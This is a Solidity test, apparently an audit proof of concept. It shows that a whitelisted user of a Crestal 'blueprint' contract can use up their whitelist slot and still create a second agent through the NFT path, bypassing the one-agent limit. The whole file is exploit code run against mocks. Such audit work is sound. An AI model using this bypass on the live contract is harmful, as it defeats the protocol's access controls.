// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;

import "./ExhibitHarness.sol";
import "../MockERC721.sol";

contract Exploit_96_L14_r1 is ExhibitHarness {
    address internal attacker;
    address internal relayer;
    MockERC721 internal nft;

    function _setup() private {
        attacker = vm.addr(0xA11CE);
        relayer = address(0xBEEF);

        _attacker(attacker);
        _protocol(address(blueprint));
        _impact("token_decimals", 18);

        nft = new MockERC721();
        blueprint.setNFTContractAddress(address(nft));
        blueprint.addWhitelistAddress(attacker);

        nft.mint(attacker, 1);
        nft.mint(attacker, 2);
    }

    function _consumeWhitelistSlot() private {
        bytes32 pid = keccak256("project-1");
        string memory prop = "proposal-1";
        string memory url = "https://app.crestal.network";

        bytes32 digest = blueprint.getRequestDeploymentDigest(pid, prop, url);
        (uint8 v, bytes32 r, bytes32 s) = vm.sign(0xA11CE, digest);
        bytes memory sig = abi.encodePacked(r, s, v);

        vm.prank(relayer);
        blueprint.createAgentWithWhitelistUsersWithSig(pid, prop, address(0), url, 1, sig);

        assertEq(uint256(uint8(blueprint.whitelistUsers(attacker))), 2, "slot not consumed");
    }

    function exploit() internal override {
        _setup();
        _consumeWhitelistSlot();

        bytes32 pid2 = keccak256("project-2");
        string memory prop2 = "proposal-2";
        string memory url = "https://app.crestal.network";

        bytes memory data = abi.encodeWithSignature(
            "createAgentWithNFT(bytes32,string,address,string,uint256)",
            pid2,
            prop2,
            address(0),
            url,
            2
        );

        vm.prank(attacker);
        bool ok = _bypass("whitelistedUserCreatesSecondAgentViaNFT", address(blueprint), data);
        assertTrue(ok, "bypass failed");

        assertEq(uint256(uint8(blueprint.nftTokenIdMap(2))), 2, "second agent not created");
        assertEq(uint256(uint8(blueprint.whitelistUsers(attacker))), 2, "whitelist status changed");
    }
}
